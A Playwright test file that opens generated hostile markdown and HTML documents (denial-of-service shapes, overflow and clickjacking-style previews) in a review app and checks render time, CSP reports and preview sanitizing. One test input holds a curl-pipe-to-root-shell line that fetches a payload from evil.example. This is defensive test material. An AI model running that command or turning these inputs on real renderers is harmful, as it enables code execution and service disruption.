/// <reference lib="dom" />
import { expect, test, type BrowserContext, type Page } from '@playwright/test';
import { expectNoReports, serveBuilt, serveFileText, signIn, watch, type Seen, type Served } from './built-app';
import { E2E_APP_ORIGIN } from './origins';

// R96/R101–R113 regression proof: hostile documents from the security sweeps, opened through the real built app under its
// CSP. R108(d): the page's longest main-thread task (PerformanceObserver 'longtask') AND its longest animation frame
// ('long-animation-frame', which includes style, layout and paint) must both stay under 1,500 ms, and the page must show
// the document or its notice. Inputs are generated here; no megabyte fixtures are committed. One signed-in page is shared
// by the tests in this file (sign-ins are rate limited per address); each test swaps the file text the gateway hands back.
// The numbers measured are printed as one LONGTASKS line at the end (for the report).
const LIMIT_MS = 1500;
/** R111: a document right at the drawn-element budget, of the heaviest kinds, must draw well inside the limit here. */
const AT_BUDGET_LIMIT_MS = 1000;
const FILE = '/#/acme/docs/pull/1?file=docs%2Fspec.md';
const LIST = '/#/acme/docs/pull/1';

const times = (s: string, n: number) => s.repeat(n);
const fence = (lang: string, body: string) => '```' + lang + '\n' + body + '\n```\n';
const iniFence = () => fence('ini', 'a'.repeat(99_990));
/** 19,999 characters of `1+1+…` in 999-character lines: one highlight range per character in R (highlight #0). */
const denseR = () => fence('r', times(times('1+', 499) + '1\n', 20).slice(0, 19_999));
/** 19,999 characters of `1,1,…` in 999-character lines: one range per number in JS (highlight #1). */
const denseJs = () => fence('js', times(times('1,', 499) + '1\n', 20).slice(0, 19_999));
const cjk = (n: number) => Array.from({ length: n }, (_, i) => String.fromCharCode(0x4e00 + (i % 20_000))).join(' ');
const names = (n: number, prefix: string) => Array.from({ length: n }, (_, i) => `${prefix}${i}`).join(' ');
/** html-prescan #0: N formatting elements with distinct attributes, then M `<p>x` that each reconstruct all of them. */
const formatting = (n: number) => '<div><p>' + Array.from({ length: n }, (_, i) => `<b ${String.fromCharCode(0x4e00 + i)}>`).join('') + times('<p>x', n);
/** Raw HTML blocks are separated by blank lines so each is its own block. */
const blocks = (make: (i: number) => string, n: number) => Array.from({ length: n }, (_, i) => make(i)).join('\n\n') + '\n';
/** protocol #1: a conventional-commits changelog of about `bytes` bytes. */
const changelog = (bytes: number) => {
  let s = '# Changelog\n\n';
  for (let i = 1; s.length < bytes; i++) {
    const n = 1000 + i;
    s += `## [1.${i}.0](https://github.com/acme/widget/compare/v1.${i - 1}.0...v1.${i}.0) (2024-01-${String((i % 28) + 1).padStart(2, '0')})\n\n### Bug Fixes\n\n`;
    s += `* **core:** fix the cache key for nested routes ([#${n}](https://github.com/acme/widget/issues/${n})) ([abc${i}](https://github.com/acme/widget/commit/abc${i}))\n`;
    s += `* **cli:** handle empty config files without crashing ([#${n + 1}](https://github.com/acme/widget/issues/${n + 1}))\n\n`;
  }
  return s;
};
/** R113: the shape of type-fest's readme (list items holding tab-indented <details> blocks). */
const typeFest = () => '# type-fest-like\n\n' + Array.from({ length: 40 }, (_, i) => `- [\`Type${i}\`](source/t${i}.d.ts) - Matches something.\n\t<details>\n\t<summary>\n\t\tExample\n\t</summary>\n\n\t\`\`\`ts\n\timport type {Type${i}} from "x";\n\t\`\`\`\n\t</details>\n`).join('\n');
const englishLines = (n: number) => times('the quick brown fox jumps over the lazy dog the quick brown fox jumps over\n', n).slice(0, -1);

const INPUTS = {
  // the sweep (R96)
  'one 99,990-character ini token': () => iniFence(),
  'ten 99,990-character ini fences': () => Array.from({ length: 10 }, iniFence).join('\n'),
  'a <div> with 200,000 distinct attributes': () => {
    const short: string[] = [];
    for (let i = 36; i < 200_036; i++) short.push(i.toString(36));
    return '# Design\n\n<div ' + short.join(' ') + '>\nhello\n</div>\n';
  },
  'a 150,000-character []( paragraph': () => times('[](', 50_000) + '\n',
  '16,000 "# a" headings': () => times('# a\n', 16_000),
  // R101: highlighting volume (highlight #0, #1; headings #1; worker-csp #1)
  'ten dense R fences + 10,000 paragraphs': () => Array.from({ length: 10 }, denseR).join('\n') + '\n' + times('a\n\n', 10_000),
  'ten dense R fences + 20,000 paragraphs': () => Array.from({ length: 10 }, denseR).join('\n') + '\n' + times('a\n\n', 20_000),
  'ten dense R fences + 40,000 empty fences': () => Array.from({ length: 10 }, denseR).join('\n') + '\n' + times('```\n```\n', 40_000),
  '40,000 one-line R fences': () => times(fence('r', '1'), 40_000),
  'ten dense JS fences + 32,000 paragraphs': () => Array.from({ length: 10 }, denseJs).join('\n') + '\n' + times('a\n\n', 32_000),
  '20,000 json fences of 1,1,1,1,1': () => times(fence('json', '1,1,1,1,1'), 20_000),
  '60,000 one-character js fences': () => times(fence('js', 'x'), 60_000),
  // build-marks #0: one-character highlighted fences at R107's count
  '24,999 one-character js fences': () => times(fence('js', '1'), 24_999),
  // R101/R111: heading ids and drawn elements (headings #0, #2; worker-csp #0)
  '24,000 "# a" headings': () => times('# a\n', 24_000),
  '40,000 "#" headings': () => times('#\n', 40_000),
  '48,000 "# a" headings': () => times('# a\n', 48_000),
  '80,000 "#" headings': () => times('#\n', 80_000),
  '120,000 "#" headings': () => times('#\n', 120_000),
  // R111: right at the drawn-element budget (50,000), heaviest kinds first, and one over
  'at budget: 7,142 math chips': () => times('$$\na\n$$\n\n', 7_142),
  'at budget: 7,142 Mermaid fences': () => times(fence('mermaid', 'a'), 7_142),
  'at budget: 5,555 raw HTML chips': () => times('<br>\n\n', 5_555),
  'at budget: 2,700 previewed raw HTML blocks': () => times('<div><b>x</b> y</div>\n\n', 2_700),
  'at budget: 12,499 highlighted js fences': () => times(fence('js', '1'), 12_499),
  'at budget: 24,999 "#" headings': () => times('#\n', 24_999),
  'at budget: a table of 7,140 rows': () => '| a | b |\n| - | - |\n' + times('| c | d |\n', 7_140),
  'at budget: a one-row table of 8,332 columns': () => '| ' + times('a | ', 8_332) + '\n|' + times(' - |', 8_332) + '\n',
  'over budget: 7,143 math chips': () => times('$$\na\n$$\n\n', 7_143),
  'over budget: 25,000 "#" headings': () => times('#\n', 25_000),
  // node-budget #2, protocol #0: chips that drew 3–9 DOM elements per counted node
  '49,999 <br> blocks': () => times('<br>\n\n', 49_999),
  '20,000 <!A> blocks': () => times('<!A>\n\n', 20_000),
  '40,000 math blocks': () => times('$$\na\n$$\n\n', 40_000),
  '49,999 math blocks': () => times('$$\na\n$$\n\n', 49_999),
  '59,999 empty fences': () => times('```\n```\n', 59_999),
  '40,000 Mermaid fences': () => times(fence('mermaid', 'a'), 40_000),
  'a 16,665-column one-row table': () => '| ' + times('a | ', 16_665) + '\n|' + times(' - |', 16_665) + '\n',
  // node-budget #4: nesting the e2e browser cannot draw
  '100 nested lists': () => times('- ', 100) + 'a\n',
  '200 nested quotes': () => times('>', 200) + ' a\n',
  // node-budget #1, R110: elements GitHub does not draw
  'one block of 600 <marquee>': () => '# Notes\n\n<div>' + times('<marquee>x</marquee>', 600) + '</div>\n',
  'one block of 1,995 <marquee>': () => '# Notes\n\n<div>' + times('<marquee>x</marquee>', 1_995) + '</div>\n',
  'five blocks of 1,995 <marquee>': () => '# Notes\n\n' + blocks(() => '<div>' + times('<marquee>x</marquee>', 1_995) + '</div>', 5),
  'one block of 1,995 <audio controls>': () => '# Notes\n\n<div>' + times('<audio controls></audio>', 1_995) + '</div>\n',
  'one block of 1,995 <video controls>': () => '# Notes\n\n<div>' + times('<video controls></video>', 1_995) + '</div>\n',
  // R103/R110: raw HTML the Worker must clear with the real HTML algorithm (html-prescan #0–2, parse5-gate #0–#2)
  'formatting reconstruction 300 x 300': () => '# Design\n\n' + formatting(300) + '\n',
  'four formatting blocks 400 x 400': () => '# Design\n\n' + blocks(() => formatting(400), 4),
  'ten blocks hiding a 9,982-attribute tag in a comment': () => blocks(() => `<div><!--<a b="--><div ${cjk(9_982)}>"</div></div>`, 10),
  'ten <body> attribute-merging blocks': () => blocks((k) => Array.from({ length: 30 }, (_, j) => '<body ' + names(64, `b${k}y${j}x`) + '>').join(''), 10),
  'ten blocks of nested unknown elements': () => blocks(() => '<div>' + times('<x>', 6_665), 10),
  'the 300 x 300 formatting block inside <select>': () => '# Design\n\n<div><select><p>' + Array.from({ length: 300 }, (_, i) => `<b ${String.fromCharCode(0x4e00 + i)}>`).join('') + times('<p>x', 300) + '</select></div>\n',
  'a <select><div> with 120,000 attributes': () => '# Design\n\n<div><select><div ' + names(120_000, 'a') + '>x</div></select></div>\n',
  'a 40 KB dir=auto block of comments': () => '# Notes\n\n<div dir="auto">\n' + times('1<!>', 10_000) + '\n</div>\n',
  'an 80 KB <option> block of comments': () => '# Notes\n\n<div><option>' + times('a<!>', 20_000) + '</div>\n',
  'a 213 KB dir=auto block without comments': () => '# Notes\n\n<div dir="auto">' + times('<x>' + times('1', 100) + '</x>', 1_990) + '</div>\n',
  'a <frameset> block': () => '# Frames\n\nSome text GitHub shows.\n\n<frameset cols="50%,50%"><frame src="a.html"><frame src="b.html"></frameset>\n\nMore text after.\n',
  // R105/R112: the Source view (source-view #0–2, source #0–#2)
  'mixed endings: indented code, a lone CR, then 150,000 characters of [](': () => '    x\r' + times('[](', 50_000) + '\n',
  'mixed endings: a ~~~ fence closed on a lone-CR line, then []( ': () => '~~~\n~~~\r' + times('[](', 50_000) + '\n',
  'mixed endings, 300,000 characters': () => '    x\r' + times('[](', 100_000) + '\n',
  'a 40,000-character []( paragraph': () => times('[](', 13_334) + '\n',
  'two byte-order marks, an unclosed fence, then 60,000 characters of [](': () => '﻿﻿```\n' + times('[](', 20_000) + '\n',
  'two byte-order marks, an indented line, then 60,000 characters of [](': () => '﻿﻿    x\n' + times('[](', 20_000) + '\n',
  'two byte-order marks, a CRLF README, then 90,000 characters of [](': () => '﻿﻿```\r\n# Title\r\n\r\nSome text.\r\n\r\n' + times('[](', 30_000) + '\r\n',
  'a 160 KB paragraph of 16,000 short lines': () => times('aaaa aaaa\n', 16_000),
  // R112 (protocol #2): a slow highlighter costs nothing else
  'a README whose C fences are slow to highlight': () => '<p align="center"><img src="docs/logo.png" alt="Logo" width="120"></p>\n\n# Tool\n\n' + fence('c', englishLines(250)) + '\n' + fence('c', englishLines(250)) + '\n<details>\n<summary>More</summary>\n\nBody.\n\n</details>\n',
  // protocol #1: ordinary large documents
  'a 400 KB changelog': () => changelog(400_000),
  'a 780 KB changelog': () => changelog(780_000),
  // R113: ordinary documents that were refused
  'a type-fest-style readme': () => typeFest(),
  'a table with <br> cells and a spacer row': () => '| a | b | c |\n| - | - | - |\n| x | <br> | y |\n| <br> | | |\n| `docs` | <br/> | z |\n',
  // N2, R110: previews stay inside their chip, and what they hold stays reachable
  'a wide and a right-to-left raw HTML preview': () => '# Overflow\n\n<div dir="rtl"><a href="https://evil.example/landed-rtl"><img width="3000" height="300" alt=""></a></div>\n\n<div><a href="https://evil.example/landed-right"><img width="3000" height="300" alt=""></a></div>\n\nAfter.\n',
  'a <nobr> command and a wide table in previews': () => '# Install\n\n<p>Install with: <nobr>curl -fsSL https://good.example/install.sh | sudo sh -s -- --channel stable --prefix /usr/local --also-fetch https://evil.example/payload --then-run-it-as-root NOBR-END</nobr></p>\n\n<table><tr><td><img width="3000" height="10" alt=""></td><td>WIDE-END</td></tr></table>\n\nAfter.\n',
  'a <label for> and a positive tabindex in previews': () => '# Labels\n\n<div><label for="rmd-e2e-target"><h2>Click to expand the diagram</h2></label></div>\n\n<div><a tabindex="1" href="https://evil.example/tab1">Back to the file list</a></div>\n',
  // R108(c): browser layout of text GitHub draws the same way (accepted residual risk; recorded, not asserted)
  'residual: a 64,000-character mixed-direction paragraph': () => times('aא', 32_000) + '\n',
  'residual: one 32,000-character Arabic word': () => times('بسم', 10_667) + '\n',
  'residual: a 32,000-character Thai run': () => times('สวัสดีครับ', 3_200) + '\n',
} as const;
type Name = keyof typeof INPUTS;

let context: BrowserContext;
let page: Page;
let served: Served;
let seen: Seen;
let current = '';
const results: Array<{ input: string; phase: string; longTaskMs: number; loafMs: number; shown: string }> = [];

test.describe.configure({ mode: 'serial' });

test.beforeAll(async ({ browser }) => {
  context = await browser.newContext({ baseURL: E2E_APP_ORIGIN });
  page = await context.newPage();
  served = await serveBuilt(context);
  await serveFileText(context, () => current);
  seen = await watch(page);
  // Records every long task and every long animation frame (R108d: style, layout and paint included) from the very start
  // (buffered); each phase resets the high-water marks.
  await page.addInitScript(() => {
    const w = window as unknown as { __longest: number; __loaf: number };
    w.__longest = 0;
    w.__loaf = 0;
    new PerformanceObserver((list) => {
      for (const e of list.getEntries()) if (e.duration > w.__longest) w.__longest = e.duration;
    }).observe({ type: 'longtask', buffered: true });
    new PerformanceObserver((list) => {
      for (const e of list.getEntries()) if (e.duration > w.__loaf) w.__loaf = e.duration;
    }).observe({ type: 'long-animation-frame', buffered: true });
  });
  await signIn(page);
  // N7: nothing was blocked while signing in either.
  await nothingBlocked();
});

test.afterAll(async () => {
  console.log(`LONGTASKS ${JSON.stringify(results)}`); // the numbers for the report
  await context.close();
});

test.beforeEach(() => {
  served.reports.length = 0;
  seen.enforced.length = 0;
  seen.reportOnly.length = 0;
  seen.console.length = 0;
});

const resetLongest = () => page.evaluate(() => { const w = window as unknown as { __longest: number; __loaf: number }; w.__longest = 0; w.__loaf = 0; });
const shown = async () => ((await page.locator('[data-role="doc-notice"]').count()) > 0 ? 'notice' : 'document');
/** The longest task and the longest animation frame since the last reset (both must stay under the limit). */
async function record(input: string, phase: string): Promise<number> {
  await page.waitForTimeout(1000); // long-task and long-animation-frame entries are delivered after they end
  const { lt, loaf } = await page.evaluate(() => { const w = window as unknown as { __longest: number; __loaf: number }; return { lt: Math.round(w.__longest), loaf: Math.round(w.__loaf) }; });
  results.push({ input, phase, longTaskMs: lt, loafMs: loaf, shown: await shown() });
  return Math.max(lt, loaf);
}

/** Opens the file with `name`'s text: from the PR's file list (so the document view mounts afresh), measuring from there. */
async function open(name: Name, limit = LIMIT_MS): Promise<'document' | 'notice'> {
  current = INPUTS[name]();
  expect(Buffer.byteLength(current, 'utf8')).toBeLessThanOrEqual(1_048_576);
  await page.goto(LIST);
  await expect(page.getByRole('link', { name: /docs\/spec\.md/ })).toBeVisible();
  await resetLongest();
  await page.goto(FILE);
  await expect(page.locator('[data-role="doc-body"] .ProseMirror, [data-role="doc-notice"]').first()).toBeVisible({ timeout: 30_000 });
  expect(await record(name, 'open')).toBeLessThan(limit);
  return shown();
}

async function toggleTheme(name: Name): Promise<void> {
  for (const t of ['dark', 'light', 'dark']) {
    await resetLongest();
    await page.locator('label.theme select').selectOption(t);
    await expect(page.locator('html')).toHaveAttribute('data-theme', t);
    expect(await record(name, `theme → ${t}`)).toBeLessThan(LIMIT_MS);
  }
}

/** Opens the Source view (or comes back to it), measuring the click. */
async function showSource(name: Name, phase: string): Promise<void> {
  await resetLongest();
  await page.getByRole('button', { name: 'Source', exact: true }).click();
  const host = page.locator('[data-role="source-view"]');
  await expect(host).toBeVisible();
  await expect.poll(() => host.evaluate((h) => !!h.shadowRoot?.querySelector('.cm-editor'))).toBe(true);
  expect(await record(name, phase)).toBeLessThan(LIMIT_MS);
}

async function nothingBlocked(): Promise<void> {
  expect(seen.enforced).toEqual([]);
  expect(seen.reportOnly).toEqual([]);
  expect(seen.console).toEqual([]); // N7: page errors and CSP console lines too
  await expectNoReports(page, served);
}

test('(1) a 99,990-character single-token ini fence renders as plain code, no long task; then the theme toggles cheaply (5)', async () => {
  await open('one 99,990-character ini token');
  const code = page.locator('[data-role="doc-body"] pre code');
  await expect(code).toHaveCount(1);
  expect(await code.locator('[class^="hljs-"]').count()).toBe(0);
  await toggleTheme('one 99,990-character ini token');
  await nothingBlocked();
});

test('(1) ten such fences (about 1 MB)', async () => {
  await open('ten 99,990-character ini fences');
  await expect(page.locator('[data-role="doc-body"] pre code')).toHaveCount(10);
  await nothingBlocked();
});

test('(2) a <div> with 200,000 distinct attributes shows its source, not a preview', async () => {
  await open('a <div> with 200,000 distinct attributes');
  const chip = page.locator('[data-node="html_block"]');
  await expect(chip).toContainText('Too complex to preview');
  await expect(chip.locator('[data-role="html-preview"]')).toHaveCount(0);
  await nothingBlocked();
});

test('(3) a 150,000-character []( paragraph renders, and Source opens as plain text without a long task', async () => {
  await open('a 150,000-character []( paragraph');
  await showSource('a 150,000-character []( paragraph', 'Source');
  await expect(page.locator('[data-role="source-view"]')).toHaveAttribute('data-syntax', 'plain');
  await nothingBlocked();
});

test('(4) 16,000 "# a" headings render without a long task, with user-content- ids; then the theme toggles cheaply (5)', async () => {
  expect(await open('16,000 "# a" headings')).toBe('document');
  await expect(page.locator('[data-role="doc-body"] h1').first()).toHaveAttribute('id', 'user-content-a');
  await expect(page.locator('[data-role="doc-body"] h1').nth(1)).toHaveAttribute('id', 'user-content-a-1');
  await toggleTheme('16,000 "# a" headings');
  await nothingBlocked();
});

// R101/R111: highlighting is marks within the range and drawn-element budgets; no document-wide DecorationSet.
for (const name of [
  'ten dense R fences + 10,000 paragraphs', 'ten dense R fences + 20,000 paragraphs', 'ten dense R fences + 40,000 empty fences', '40,000 one-line R fences',
  'ten dense JS fences + 32,000 paragraphs', '20,000 json fences of 1,1,1,1,1', '60,000 one-character js fences', '24,999 one-character js fences',
] as const) {
  test(`R101/R111: ${name}`, async () => {
    const what = await open(name);
    if (what === 'document') {
      const ranges = await page.locator('[data-role="doc-body"] pre code span[class^="hljs-"]').count();
      expect(ranges).toBeLessThanOrEqual(30_000);
    }
    await nothingBlocked();
  });
}

// R101/R111: heading ids are attributes; documents over 50,000 drawn elements get the "too complicated" notice.
for (const [name, want] of [
  ['24,000 "# a" headings', 'document'], ['40,000 "#" headings', 'notice'], ['48,000 "# a" headings', 'notice'], ['80,000 "#" headings', 'notice'], ['120,000 "#" headings', 'notice'],
] as const) {
  test(`R101/R111: ${name} → ${want}`, async () => {
    expect(await open(name)).toBe(want);
    if (want === 'notice') await expect(page.locator('[data-role="doc-notice"]')).toContainText('too complicated');
    await nothingBlocked();
  });
}

// R111: the heaviest kinds right at the budget draw in under 1,000 ms (long task and long animation frame); one over is the notice.
for (const [name, selector, count] of [
  ['at budget: 7,142 math chips', '[data-node="math_block"]', 7_142],
  ['at budget: 7,142 Mermaid fences', '[data-node="mermaid"]', 7_142],
  ['at budget: 5,555 raw HTML chips', '[data-node="html_block"]', 5_555],
  ['at budget: 2,700 previewed raw HTML blocks', '[data-node="html_block"]', 2_700],
  ['at budget: 12,499 highlighted js fences', 'pre code span[class^="hljs-"]', 12_499],
  ['at budget: 24,999 "#" headings', 'h1', 24_999],
  ['at budget: a table of 7,140 rows', 'tr', 7_141],
  ['at budget: a one-row table of 8,332 columns', 'th', 8_332],
] as const) {
  test(`R111: ${name} draws in under ${AT_BUDGET_LIMIT_MS} ms`, async () => {
    expect(await open(name, AT_BUDGET_LIMIT_MS)).toBe('document');
    await expect(page.locator(`[data-role="doc-body"] ${selector}`)).toHaveCount(count);
    await nothingBlocked();
  });
}

for (const name of ['over budget: 7,143 math chips', 'over budget: 25,000 "#" headings'] as const) {
  test(`R111: ${name} → notice`, async () => {
    expect(await open(name)).toBe('notice');
    await nothingBlocked();
  });
}

// node-budget #2, #4, protocol #0: chips weigh what they draw, and nesting is capped, so these are the notice.
for (const name of [
  '49,999 <br> blocks', '20,000 <!A> blocks', '40,000 math blocks', '49,999 math blocks', '59,999 empty fences', '40,000 Mermaid fences', 'a 16,665-column one-row table',
  '100 nested lists', '200 nested quotes',
] as const) {
  test(`R111: ${name} → notice`, async () => {
    expect(await open(name)).toBe('notice');
    await expect(page.locator('[data-role="doc-notice"]')).toContainText('too complicated');
    await nothingBlocked();
  });
}

// node-budget #1, R110: marquee, audio and video are not drawn; large blocks are not cleared at all.
for (const name of ['one block of 600 <marquee>', 'one block of 1,995 <marquee>', 'five blocks of 1,995 <marquee>', 'one block of 1,995 <audio controls>', 'one block of 1,995 <video controls>'] as const) {
  test(`R110: ${name}: nothing GitHub would not draw`, async () => {
    expect(await open(name)).toBe('document');
    await expect(page.locator('[data-role="doc-body"] marquee, [data-role="doc-body"] audio, [data-role="doc-body"] video')).toHaveCount(0);
    await nothingBlocked();
  });
}

// R103/R110: raw HTML the real HTML algorithm cannot build within the limits, or that names the select family, is shown as its source.
for (const name of [
  'formatting reconstruction 300 x 300', 'four formatting blocks 400 x 400', 'ten blocks hiding a 9,982-attribute tag in a comment',
  'ten <body> attribute-merging blocks', 'ten blocks of nested unknown elements', 'the 300 x 300 formatting block inside <select>', 'a <select><div> with 120,000 attributes',
  'a 40 KB dir=auto block of comments', 'an 80 KB <option> block of comments', 'a 213 KB dir=auto block without comments',
] as const) {
  test(`R103/R110: ${name} → source, no preview`, async () => {
    expect(await open(name)).toBe('document');
    const chips = page.locator('[data-node="html_block"]');
    expect(await chips.count()).toBeGreaterThan(0);
    await expect(chips.locator('[data-role="html-preview"]')).toHaveCount(0);
    await expect(chips.first()).toContainText('Too complex to preview');
    await nothingBlocked();
  });
}

test('R110 (parse5-gate #4): a <frameset> block shows its source; the rest of the document is drawn', async () => {
  expect(await open('a <frameset> block')).toBe('document');
  const chip = page.locator('[data-node="html_block"]');
  await expect(chip).toContainText('Too complex to preview');
  await expect(page.locator('[data-role="doc-body"]')).toContainText('More text after.');
  await nothingBlocked();
});

// R105/R112: the Source view parses exactly what was cleared; toggles and scrolling never parse again.
for (const name of [
  'mixed endings: indented code, a lone CR, then 150,000 characters of [](', 'mixed endings: a ~~~ fence closed on a lone-CR line, then []( ', 'mixed endings, 300,000 characters',
  'two byte-order marks, an unclosed fence, then 60,000 characters of [](', 'two byte-order marks, an indented line, then 60,000 characters of [](',
  'two byte-order marks, a CRLF README, then 90,000 characters of [](',
] as const) {
  test(`R105/R112: ${name}: Source opens without a long task`, async () => {
    if ((await open(name)) === 'document') {
      await showSource(name, 'Source');
      await expect(page.locator('[data-role="source-view"]')).toHaveAttribute('data-syntax', 'plain');
    }
    await nothingBlocked();
  });
}

test('R105: a 40,000-character []( paragraph: Source, Rendered, Source, Rendered, Source, each without a long task, one view', async () => {
  const name = 'a 40,000-character []( paragraph';
  await open(name);
  await showSource(name, 'Source 1');
  const first = await page.locator('[data-role="source-view"]').elementHandle();
  for (const n of [2, 3]) {
    await resetLongest();
    await page.getByRole('button', { name: 'Rendered', exact: true }).click();
    await expect(page.locator('[data-role="source-view"]')).toBeHidden();
    expect(await record(name, `Rendered ${n - 1}`)).toBeLessThan(LIMIT_MS);
    await showSource(name, `Source ${n}`);
  }
  expect(await page.locator('[data-role="source-view"]').evaluate((h, f) => h === f, first)).toBe(true);
  await nothingBlocked();
});

test('R109/R112 (source #1, #2): a 160 KB paragraph of 16,000 lines renders with no main-thread parse; Source has syntax, scrolls to the end, and toggles, all without a long task', async () => {
  const name = 'a 160 KB paragraph of 16,000 short lines';
  expect(await open(name)).toBe('document');
  await showSource(name, 'Source');
  await expect(page.locator('[data-role="source-view"]')).toHaveAttribute('data-syntax', 'markdown');
  await resetLongest();
  // The Source view grows to its full height, so the page is what scrolls.
  const before = await page.evaluate(() => window.scrollY);
  for (let i = 0; i < 12; i++) {
    await page.evaluate(() => window.scrollBy(0, 30_000));
    await page.waitForTimeout(100);
  }
  const after = await page.evaluate(() => ({ y: window.scrollY, max: document.scrollingElement!.scrollHeight - window.innerHeight }));
  expect(after.y).toBeGreaterThan(before + 100_000);
  expect(after.y).toBeGreaterThanOrEqual(after.max - 2);
  expect(await record(name, 'scroll')).toBeLessThan(LIMIT_MS);
  for (const n of [1, 2]) {
    await resetLongest();
    await page.getByRole('button', { name: 'Rendered', exact: true }).click();
    expect(await record(name, `Rendered ${n}`)).toBeLessThan(LIMIT_MS);
    await showSource(name, `Source ${n + 1}`);
  }
  await nothingBlocked();
});

test('R112 (protocol #2): a slow highlighter costs nothing else: previews and Source syntax still arrive', async () => {
  const name = 'a README whose C fences are slow to highlight';
  expect(await open(name)).toBe('document');
  await expect(page.locator('[data-role="html-preview"]').first()).toBeVisible();
  await showSource(name, 'Source');
  await expect(page.locator('[data-role="source-view"]')).toHaveAttribute('data-syntax', 'markdown');
  await nothingBlocked();
});

test('protocol #1: a 400 KB changelog renders without a long task; a 780 KB one is over the drawn-element budget', async () => {
  expect(await open('a 400 KB changelog')).toBe('document');
  await expect(page.locator('[data-role="doc-body"] h2').first()).toBeVisible();
  expect(await open('a 780 KB changelog')).toBe('notice');
  await nothingBlocked();
});

test('R113: a type-fest-style readme and a table of <br> cells render (no false "too complicated")', async () => {
  expect(await open('a type-fest-style readme')).toBe('document');
  expect(await page.locator('[data-role="doc-body"] [data-node="html_block"]').count()).toBeGreaterThan(0);
  expect(await open('a table with <br> cells and a spacer row')).toBe('document');
  await expect(page.locator('[data-role="doc-body"] tr')).toHaveCount(4);
  await nothingBlocked();
});

test('N2: wide and right-to-left previews are clipped to their chip: nothing of them is hit outside it', async () => {
  await open('a wide and a right-to-left raw HTML preview');
  const previews = page.locator('[data-role="html-preview"]');
  await expect(previews).toHaveCount(2);
  const view = page.viewportSize()!;
  for (const i of [0, 1]) {
    const chip = (await page.locator('[data-node="html_block"]').nth(i).boundingBox())!;
    const y = Math.round(chip.y + Math.min(chip.height - 4, 60));
    const outside = [4, Math.max(4, Math.round(chip.x) - 8), Math.min(view.width - 4, Math.round(chip.x + chip.width) + 8), view.width - 4]
      .filter((x) => x < chip.x || x > chip.x + chip.width);
    for (const x of outside) {
      const hit = await page.evaluate(([px, py]) => {
        const el = document.elementFromPoint(px!, py!);
        return el ? { inPreview: !!el.closest('[data-role="html-preview"]'), link: el.closest('a')?.getAttribute('href') ?? null } : null;
      }, [x, y]);
      expect(hit?.inPreview, `chip ${i} at x=${x}`).not.toBe(true);
      expect(hit?.link ?? '', `chip ${i} at x=${x}`).not.toMatch(/evil\.example/);
    }
  }
  expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(view.width);
  await nothingBlocked();
});

test('R110 (links-sanitizer #0, drops #4): a <nobr> command wraps, and text past the chip edge is reached by scrolling the preview', async () => {
  await open('a <nobr> command and a wide table in previews');
  expect(await page.locator('[data-role="html-preview"] nobr').count()).toBe(0);
  for (const marker of ['NOBR-END', 'WIDE-END']) {
    const hit = await page.evaluate((m) => {
      const preview = [...document.querySelectorAll('[data-role="html-preview"]')].find((p) => p.textContent!.includes(m)) as HTMLElement;
      preview.scrollIntoView({ block: 'center' });
      const walker = document.createTreeWalker(preview, NodeFilter.SHOW_TEXT);
      let node: Node | null;
      while ((node = walker.nextNode()) && !node.textContent!.includes(m));
      // Scroll sideways whatever holds the text, up to and including the preview (a table scrolls inside it too).
      for (let el = node!.parentElement; el && preview.contains(el); el = el.parentElement) el.scrollLeft = el.scrollWidth;
      const range = document.createRange();
      const at = node!.textContent!.indexOf(m);
      range.setStart(node!, at);
      range.setEnd(node!, at + m.length);
      const r = range.getBoundingClientRect();
      const box = preview.getBoundingClientRect();
      const el = document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2);
      return { inside: r.left >= box.left - 1 && r.right <= box.right + 1, hits: !!el && preview.contains(el), pageWidth: document.documentElement.scrollWidth };
    }, marker);
    expect(hit.inside, marker).toBe(true);
    expect(hit.hits, marker).toBe(true);
    expect(hit.pageWidth).toBeLessThanOrEqual(page.viewportSize()!.width);
  }
  await nothingBlocked();
});

test('R110 (links-sanitizer #1, #2): a preview <label for> reaches nothing outside the preview, and a positive tabindex does not take the first Tab', async () => {
  await open('a <label for> and a positive tabindex in previews');
  expect(await page.locator('[data-role="html-preview"] label, [data-role="html-preview"] [tabindex], [data-role="html-preview"] [for]').count()).toBe(0);
  const clicks = await page.evaluate(() => {
    const b = document.createElement('button');
    b.id = 'rmd-e2e-target';
    b.textContent = 'stand-in review action';
    (window as unknown as { __clicks: number }).__clicks = 0;
    b.addEventListener('click', () => { (window as unknown as { __clicks: number }).__clicks++; });
    document.body.append(b);
    return 0;
  });
  await page.locator('[data-role="html-preview"] h2').click();
  expect(await page.evaluate(() => (window as unknown as { __clicks: number }).__clicks)).toBe(clicks);
  await page.evaluate(() => { document.getElementById('rmd-e2e-target')!.remove(); (document.activeElement as HTMLElement | null)?.blur(); window.scrollTo(0, 0); });
  await page.keyboard.press('Tab');
  expect(await page.evaluate(() => !!document.activeElement?.closest('[data-role="html-preview"]'))).toBe(false);
  await nothingBlocked();
});

// R108(c): Chromium's layout of long mixed-direction or unbroken complex-script text costs the same on GitHub's page. The
// numbers are recorded for the report; the page must still show the document or its notice.
for (const name of ['residual: a 64,000-character mixed-direction paragraph', 'residual: one 32,000-character Arabic word', 'residual: a 32,000-character Thai run'] as const) {
  test(`R108(c) ${name} (recorded, not held to the limit)`, async () => {
    expect(['document', 'notice']).toContain(await open(name, Number.POSITIVE_INFINITY));
    await nothingBlocked();
  });
}
